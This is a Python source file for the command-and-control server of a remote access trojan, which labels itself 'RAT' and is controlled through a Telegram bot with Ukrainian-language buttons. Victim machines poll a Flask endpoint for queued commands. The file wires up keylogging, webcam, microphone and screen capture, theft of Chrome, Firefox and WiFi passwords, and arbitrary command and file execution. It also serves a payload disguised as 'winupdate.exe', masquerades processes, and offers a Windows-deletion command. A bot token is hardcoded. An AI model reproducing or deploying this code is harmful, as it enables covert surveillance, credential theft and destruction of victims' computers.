import telebot
from telebot import types
from flask import Flask, jsonify, request
import threading
import time
import os
import base64
import requests
from PIL import Image
import io
from telebot import apihelper

apihelper.ENABLE_MIDDLEWARE = True

BOT_TOKEN = "9292604899:AAER8QfMEMY7d7wf5qhztP5VZjJju-9f388"
SECRET_KEY = "Revazz"

bot = telebot.TeleBot(BOT_TOKEN)
app = Flask(__name__)

devices = {}
active_admin_target = {}
rename_await = {}
pending_file_upload = {}
pending_process_kill = {}

PORT = int(os.environ.get('SERVER_PORT', 20068))

last_command_time = {}
REQUEST_INTERVAL = 1.0

def rate_limit(chat_id):
    now = time.time()
    if chat_id in last_command_time:
        if now - last_command_time[chat_id] < REQUEST_INTERVAL:
            return False
    last_command_time[chat_id] = now
    return True

@app.before_request
def restrict_ip():
    pass

@app.route('/get_command/<key>/<hwid>/<hostname>', methods=['GET', 'POST'])
def get_command(key, hwid, hostname):
    global devices
    if key != SECRET_KEY:
        return jsonify({"command": "none", "arg": ""})
    
    if hwid not in devices:
        devices[hwid] = {
            "hostname": hostname,
            "custom_name": hostname,
            "command": "none",
            "arg": "",
            "last_ping": time.time()
        }
    
    devices[hwid]["last_ping"] = time.time()
    
    if request.method == 'POST':
        data = request.get_json()
        if data:
            admin_id = devices[hwid].get('admin_id')
            if admin_id:
                try:
                    if 'screenshot' in data:
                        try:
                            img_data = base64.b64decode(data['screenshot'])
                            img = Image.open(io.BytesIO(img_data))
                            img.thumbnail((800, 600))
                            img_bytes = io.BytesIO()
                            img.save(img_bytes, format='JPEG', quality=40)
                            bot.send_photo(admin_id, img_bytes.getvalue())
                        except:
                            bot.send_photo(admin_id, data['screenshot'])
                    
                    elif 'rdp' in data:
                        try:
                            img_data = base64.b64decode(data['rdp'])
                            bot.send_photo(admin_id, img_data)
                        except:
                            pass
                    
                    elif 'webcam_stream' in data:
                        try:
                            img_data = base64.b64decode(data['webcam_stream'])
                            bot.send_photo(admin_id, img_data)
                        except:
                            pass
                    
                    elif 'log' in data:
                        log_text = data['log'][:4000]
                        if len(log_text) > 3000:
                            parts = [log_text[i:i+3000] for i in range(0, len(log_text), 3000)]
                            for part in parts:
                                bot.send_message(admin_id, f"📝 {part}")
                        else:
                            bot.send_message(admin_id, f"📝 {log_text}")
                    
                    elif 'webcam' in data:
                        try:
                            img_data = base64.b64decode(data['webcam'])
                            img = Image.open(io.BytesIO(img_data))
                            img.thumbnail((640, 480))
                            img_bytes = io.BytesIO()
                            img.save(img_bytes, format='JPEG', quality=40)
                            bot.send_photo(admin_id, img_bytes.getvalue())
                        except:
                            bot.send_photo(admin_id, data['webcam'])
                    
                    elif 'mic' in data:
                        try:
                            audio_data = base64.b64decode(data['mic'])
                            bot.send_audio(admin_id, audio_data)
                        except:
                            pass
                    
                    elif 'processes' in data:
                        bot.send_message(admin_id, f"📊 Процеси:\n{data['processes'][:3000]}")
                    
                    elif 'file_content' in data:
                        try:
                            file_data = base64.b64decode(data['file_content'])
                            bot.send_document(admin_id, file_data, filename='screen_record.avi')
                            bot.send_message(admin_id, "✅ Відео отримано!")
                        except Exception as e:
                            bot.send_message(admin_id, f"❌ Помилка відео: {str(e)}")
                
                except Exception as e:
                    print(f"Telegram error: {e}")
        return jsonify({"status": "ok"})
    
    cmd = devices[hwid]["command"]
    arg = devices[hwid]["arg"]
    devices[hwid]["command"] = "none"
    devices[hwid]["arg"] = ""
    return jsonify({"command": cmd, "arg": arg})

# ===== ЕНДПОІНТ ДЛЯ АВТОСКАЧУВАННЯ =====
@app.route('/download/<key>', methods=['GET'])
def download_file(key):
    if key != SECRET_KEY:
        return "Access denied", 403
    try:
        # Шлях до файлу, який буде скачувати клієнт
        file_path = "winupdate.exe"  # або шлях до твого скомпільованого файлу
        if os.path.exists(file_path):
            return send_file(file_path, as_attachment=True)
        else:
            return "File not found", 404
    except:
        return "Error", 500

def show_main_menu(chat_id):
    markup = types.ReplyKeyboardMarkup(resize_keyboard=True)
    markup.add("🖥️ Список пристроїв", "🔄 Оновити статус")
    bot.send_message(chat_id, "Головне меню.", reply_markup=markup)

@bot.message_handler(commands=['start', 'menu'])
def start_cmd(message):
    chat_id = message.chat.id
    for hwid in devices:
        devices[hwid]['admin_id'] = chat_id
    show_main_menu(chat_id)

@bot.message_handler(func=lambda msg: True)
def handle_text(message):
    chat_id = message.chat.id
    text = message.text

    if not rate_limit(chat_id):
        bot.send_message(chat_id, "⏳ Зачекайте 1 секунду між командами")
        return

    for hwid in devices:
        devices[hwid]['admin_id'] = chat_id

    if chat_id in rename_await:
        hwid = rename_await[chat_id]
        if hwid in devices:
            devices[hwid]["custom_name"] = text
            bot.send_message(chat_id, f"✅ Пристрій підписано: {text}")
        del rename_await[chat_id]
        show_main_menu(chat_id)
        return

    if chat_id in pending_file_upload:
        hwid = pending_file_upload[chat_id]
        if hwid in devices:
            try:
                if message.document:
                    file_info = bot.get_file(message.document.file_id)
                    downloaded_file = bot.download_file(file_info.file_path)
                    b64_file = base64.b64encode(downloaded_file).decode('utf-8')
                    devices[hwid]["command"] = "upload_file"
                    devices[hwid]["arg"] = f"{message.document.file_name}|{b64_file}"
                    bot.send_message(chat_id, f"✅ Файл завантажено на {devices[hwid]['custom_name']}")
                else:
                    if text.startswith('http'):
                        devices[hwid]["command"] = "open_chrome"
                        devices[hwid]["arg"] = text
                        bot.send_message(chat_id, f"🌐 Відкриваю {text} в Хромі")
                    else:
                        devices[hwid]["command"] = "custom_command"
                        devices[hwid]["arg"] = text
                        bot.send_message(chat_id, f"✅ Команду виконано на {devices[hwid]['custom_name']}")
            except Exception as e:
                bot.send_message(chat_id, f"❌ Помилка: {str(e)}")
        del pending_file_upload[chat_id]
        show_main_menu(chat_id)
        return

    if chat_id in pending_process_kill:
        hwid = pending_process_kill[chat_id]
        if hwid in devices:
            devices[hwid]["command"] = "kill_process"
            devices[hwid]["arg"] = text
            bot.send_message(chat_id, f"✅ Запит на завершення процесу {text} відправлено")
        del pending_process_kill[chat_id]
        show_main_menu(chat_id)
        return

    if text in ["🖥️ Список пристроїв", "🔄 Оновити статус"]:
        markup = types.InlineKeyboardMarkup(row_width=1)
        now = time.time()
        for hwid, info in devices.items():
            status = "🟢" if now - info["last_ping"] < 15 else "🔴"
            btn_text = f"{status} {info['custom_name']} ({info['hostname']})"
            markup.add(types.InlineKeyboardButton(text=btn_text, callback_data=f"manage_{hwid}"))
        if not devices:
            bot.send_message(chat_id, "Немає пристроїв")
        else:
            bot.send_message(chat_id, "Оберіть пристрій:", reply_markup=markup)
        return

    if chat_id in active_admin_target:
        hwid = active_admin_target[chat_id]
        if hwid not in devices or time.time() - devices[hwid]["last_ping"] > 15:
            bot.send_message(chat_id, "Пристрій offline!")
            return

        cmd = ""
        arg = ""
        
        # ОСНОВНІ КОМАНДИ
        if text == "📸 Скрін":
            cmd = "screenshot"
        elif text == "🎥 Вебкамера":
            cmd = "webcam"
        elif text == "🎤 Мікрофон (10с)":
            cmd = "mic"
            arg = "10"
        elif text == "⌨️ Кейлогер (вкл)":
            cmd = "keylog_on"
        elif text == "⌨️ Кейлогер (викл)":
            cmd = "keylog_off"
        elif text == "📂 Завантажити файл":
            pending_file_upload[chat_id] = hwid
            bot.send_message(chat_id, "📤 Надішліть файл")
            return
        elif text == "📥 Скачати файл":
            bot.send_message(chat_id, "📥 Введіть шлях до файлу")
            pending_file_upload[chat_id] = hwid
        elif text == "📊 Список процесів":
            cmd = "list_processes"
        elif text == "❌ Завершити процес":
            pending_process_kill[chat_id] = hwid
            bot.send_message(chat_id, "⛔ Введіть PID або назву процесу")
            return
        elif text == "🔊 Гучність +10%":
            cmd = "volume"
            arg = "+10"
        elif text == "🔉 Гучність -10%":
            cmd = "volume"
            arg = "-10"
        elif text == "🔇 Без звуку":
            cmd = "volume"
            arg = "0"
        elif text == "🌐 Відкрити URL":
            bot.send_message(chat_id, "🔗 Введіть URL")
            pending_file_upload[chat_id] = hwid
        elif text == "🌐 Відкрити в Хромі":
            bot.send_message(chat_id, "🔗 Введіть URL для відкриття в Хромі")
            pending_file_upload[chat_id] = hwid
        elif text == "▶️ Запустити EXE":
            bot.send_message(chat_id, "📁 Введіть шлях до EXE")
            pending_file_upload[chat_id] = hwid
        elif text == "💬 Повідомлення":
            bot.send_message(chat_id, "📝 Введіть текст")
            pending_file_upload[chat_id] = hwid
        elif text == "🖥️ Шпалери":
            bot.send_message(chat_id, "🖼️ Введіть URL зображення")
            pending_file_upload[chat_id] = hwid
        elif text == "⏹️ Вимкнути монітор":
            cmd = "monitor_off"
        elif text == "🔄 Перезавантажити":
            cmd = "reboot"
        elif text == "⏸️ Гібернація":
            cmd = "hibernate"
        elif text == "🔒 Блокувати":
            cmd = "lock"
        elif text == "📀 Відкрити CD":
            cmd = "open_cd"
        elif text == "🖱️ Блок мишки":
            cmd = "block_mouse"
        elif text == "🖱️ Розблокувати мишку":
            cmd = "unblock_mouse"
        elif text == "⌨️ Блок клавіатури":
            cmd = "block_keyboard"
        elif text == "⌨️ Розблокувати клавіатуру":
            cmd = "unblock_keyboard"
        elif text == "⌨️ Клавіша":
            bot.send_message(chat_id, "⌨️ Введіть клавішу")
            pending_file_upload[chat_id] = hwid
        elif text == "💀 Скрімер (5с)":
            cmd = "screamer"
            arg = "5"
        elif text == "💀 Видалення Windows":
            cmd = "fake_delete"
        elif text == "ℹ️ Система":
            cmd = "system_info"
        elif text == "🪟 Список вікон":
            cmd = "list_windows"
        elif text == "🚀 Запустити прогу":
            bot.send_message(chat_id, "📁 Введіть шлях до програми")
            pending_file_upload[chat_id] = hwid
        elif text == "⛔ Закрити прогу":
            bot.send_message(chat_id, "❌ Введіть назву процесу (напр. notepad.exe)")
            pending_file_upload[chat_id] = hwid
        elif text == "📂 Відкрити файл":
            bot.send_message(chat_id, "📁 Введіть шлях до файлу")
            pending_file_upload[chat_id] = hwid
        elif text == "📁 Створити папку":
            bot.send_message(chat_id, "📁 Введіть шлях папки")
            pending_file_upload[chat_id] = hwid
        elif text == "🗑️ Видалити файл":
            bot.send_message(chat_id, "🗑️ Введіть шлях до файлу")
            pending_file_upload[chat_id] = hwid
        elif text == "📝 Повідомлення (кастом)":
            bot.send_message(chat_id, "📝 Введіть текст")
            pending_file_upload[chat_id] = hwid
        elif text == "📐 Роздільна здатність":
            bot.send_message(chat_id, "📐 Введіть: 1920x1080")
            pending_file_upload[chat_id] = hwid
        elif text == "🎥 Запис екрану (10с)":
            cmd = "screen_record"
            arg = "10"
        elif text == "🖥️ Диспетчер задач":
            cmd = "open_task_manager"
        elif text == "💻 Командний рядок":
            cmd = "open_cmd"
        elif text == "🔄 Перезапустити Explorer":
            cmd = "restart_explorer"
        elif text == "🌍 Публічна IP":
            cmd = "get_ip"
        elif text == "📝 Блокнот":
            cmd = "open_notepad"
        elif text == "🧮 Калькулятор":
            cmd = "open_calc"
        elif text == "🎨 Paint":
            cmd = "open_paint"
        elif text == "🌐 Браузер":
            bot.send_message(chat_id, "🌐 Введіть URL або залиште пустим для Google")
            pending_file_upload[chat_id] = hwid
        elif text == "🕒 Дата/Час":
            cmd = "show_datetime"
        elif text == "⚙️ Панель керування":
            cmd = "open_control_panel"
        elif text == "⚙️ Налаштування":
            cmd = "open_settings"
        elif text == "🔋 Батарея":
            cmd = "battery_info"
        elif text == "💾 Відкрити диск":
            bot.send_message(chat_id, "💾 Введіть букву диска (напр. C:)")
            pending_file_upload[chat_id] = hwid
        elif text == "🔇 Вимкнути звук":
            cmd = "mute_sound"
        elif text == "🔊 Увімкнути звук":
            cmd = "unmute_sound"
        elif text == "🔄 Перевернути екран":
            cmd = "reverse_screen"
        elif text == "🎨 Інвертувати кольори":
            cmd = "invert_colors"
        elif text == "💀 Фейковий вірус":
            cmd = "fake_virus"
        elif text == "🔊 Безперервний писк":
            cmd = "endless_beep"
        elif text == "💿 Відкрити CD":
            cmd = "cd_eject"
        elif text == "🖱️ Тремтіння мишки":
            cmd = "mouse_jitter"
        elif text == "⌨️ Спам клавіатури":
            cmd = "keyboard_spam"
        elif text == "🔊 Випадковий звук":
            cmd = "random_sound"
        elif text == "🌐 Випадковий сайт":
            cmd = "open_random_website"
        elif text == "🖥️ Скрінсейвер":
            cmd = "screensaver"
        elif text == "🖥️ RDP (вкл)":
            cmd = "remote_desktop_start"
        elif text == "🖥️ RDP (викл)":
            cmd = "remote_desktop_stop"
        elif text == "🎥 Вебкамера (стрім вкл)":
            cmd = "webcam_stream_start"
        elif text == "🎥 Вебкамера (стрім викл)":
            cmd = "webcam_stream_stop"
        elif text == "🔑 Паролі Chrome":
            cmd = "get_chrome_passwords"
        elif text == "🔑 Паролі Firefox":
            cmd = "get_firefox_passwords"
        elif text == "🔑 Паролі WiFi":
            cmd = "get_wifi_passwords"
        elif text == "💀 Самознищення RAT":
            cmd = "self_destruct"
        elif text == "🔀 Маскування":
            bot.send_message(chat_id, "🔀 Введіть ім'я процесу (напр. svchost.exe)")
            pending_file_upload[chat_id] = hwid
        elif text == "💀 Синій екран (BSOD)":
            cmd = "bsod"
        elif text == "💀 Знесення Windows":
            cmd = "real_delete_windows"
        elif text == "↩️ Назад":
            del active_admin_target[chat_id]
            show_main_menu(chat_id)
            return

        if cmd:
            devices[hwid]["command"] = cmd
            if arg:
                devices[hwid]["arg"] = arg
            bot.send_message(chat_id, f"✅ Команда виконана на {devices[hwid]['custom_name']}")
        return

@bot.callback_query_handler(func=lambda call: True)
def callback_inline(call):
    chat_id = call.message.chat.id
    if call.data.startswith("manage_"):
        hwid = call.data.split("manage_")[-1]
        active_admin_target[chat_id] = hwid
        if hwid in devices:
            devices[hwid]['admin_id'] = chat_id
        markup = types.InlineKeyboardMarkup(row_width=2)
        markup.add(
            types.InlineKeyboardButton("✏️ Підписати", callback_data=f"rename_{hwid}"),
            types.InlineKeyboardButton("🎮 Пульт", callback_data=f"panel_{hwid}")
        )
        bot.send_message(chat_id, f"⚙️ Керування: {devices[hwid]['custom_name']}", reply_markup=markup)
    elif call.data.startswith("rename_"):
        hwid = call.data.split("rename_")[-1]
        rename_await[chat_id] = hwid
        bot.send_message(chat_id, "📝 Введіть нове ім'я:")
    elif call.data.startswith("panel_"):
        hwid = call.data.split("panel_")[-1]
        if hwid in devices:
            devices[hwid]['admin_id'] = chat_id
        markup = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
        buttons = [
            "📸 Скрін", "🎥 Вебкамера", "🎤 Мікрофон (10с)",
            "⌨️ Кейлогер (вкл)", "⌨️ Кейлогер (викл)",
            "📂 Завантажити файл", "📥 Скачати файл",
            "📊 Список процесів", "❌ Завершити процес",
            "🔊 Гучність +10%", "🔉 Гучність -10%", "🔇 Без звуку",
            "🌐 Відкрити URL", "🌐 Відкрити в Хромі", "▶️ Запустити EXE",
            "💬 Повідомлення", "🖥️ Шпалери", "⏹️ Вимкнути монітор",
            "🔄 Перезавантажити", "⏸️ Гібернація", "🔒 Блокувати",
            "📀 Відкрити CD", "🖱️ Блок мишки", "🖱️ Розблокувати мишку",
            "⌨️ Блок клавіатури", "⌨️ Розблокувати клавіатуру", "⌨️ Клавіша",
            "💀 Скрімер (5с)", "💀 Видалення Windows",
            "ℹ️ Система", "🪟 Список вікон",
            "🚀 Запустити прогу", "⛔ Закрити прогу",
            "📂 Відкрити файл", "📁 Створити папку", "🗑️ Видалити файл",
            "📝 Повідомлення (кастом)", "📐 Роздільна здатність",
            "🎥 Запис екрану (10с)", "🖥️ Диспетчер задач",
            "💻 Командний рядок", "🔄 Перезапустити Explorer",
            "🌍 Публічна IP", "📝 Блокнот", "🧮 Калькулятор", "🎨 Paint",
            "🌐 Браузер", "🕒 Дата/Час",
            "⚙️ Панель керування", "⚙️ Налаштування",
            "🔋 Батарея", "💾 Відкрити диск",
            "🔇 Вимкнути звук", "🔊 Увімкнути звук",
            "🔄 Перевернути екран", "🎨 Інвертувати кольори",
            "💀 Фейковий вірус", "🔊 Безперервний писк",
            "💿 Відкрити CD", "🖱️ Тремтіння мишки",
            "⌨️ Спам клавіатури", "🔊 Випадковий звук",
            "🌐 Випадковий сайт", "🖥️ Скрінсейвер",
            "🖥️ RDP (вкл)", "🖥️ RDP (викл)",
            "🎥 Вебкамера (стрім вкл)", "🎥 Вебкамера (стрім викл)",
            "🔑 Паролі Chrome", "🔑 Паролі Firefox", "🔑 Паролі WiFi",
            "💀 Самознищення RAT", "🔀 Маскування",
            "💀 Синій екран (BSOD)", "💀 Знесення Windows",
            "↩️ Назад"
        ]
        for btn in buttons:
            markup.add(btn)
        bot.send_message(chat_id, f"🕹️ Пульт: {devices[hwid]['custom_name']}", reply_markup=markup)

def run_bot():
    try:
        bot.polling(none_stop=True, interval=0)
    except Exception as e:
        print(f"Bot error: {e}")
        time.sleep(5)
        run_bot()

threading.Thread(target=run_bot, daemon=True).start()

if __name__ == '__main__':
    print(f"Starting server on port {PORT}")
    app.run(host='0.0.0.0', port=PORT)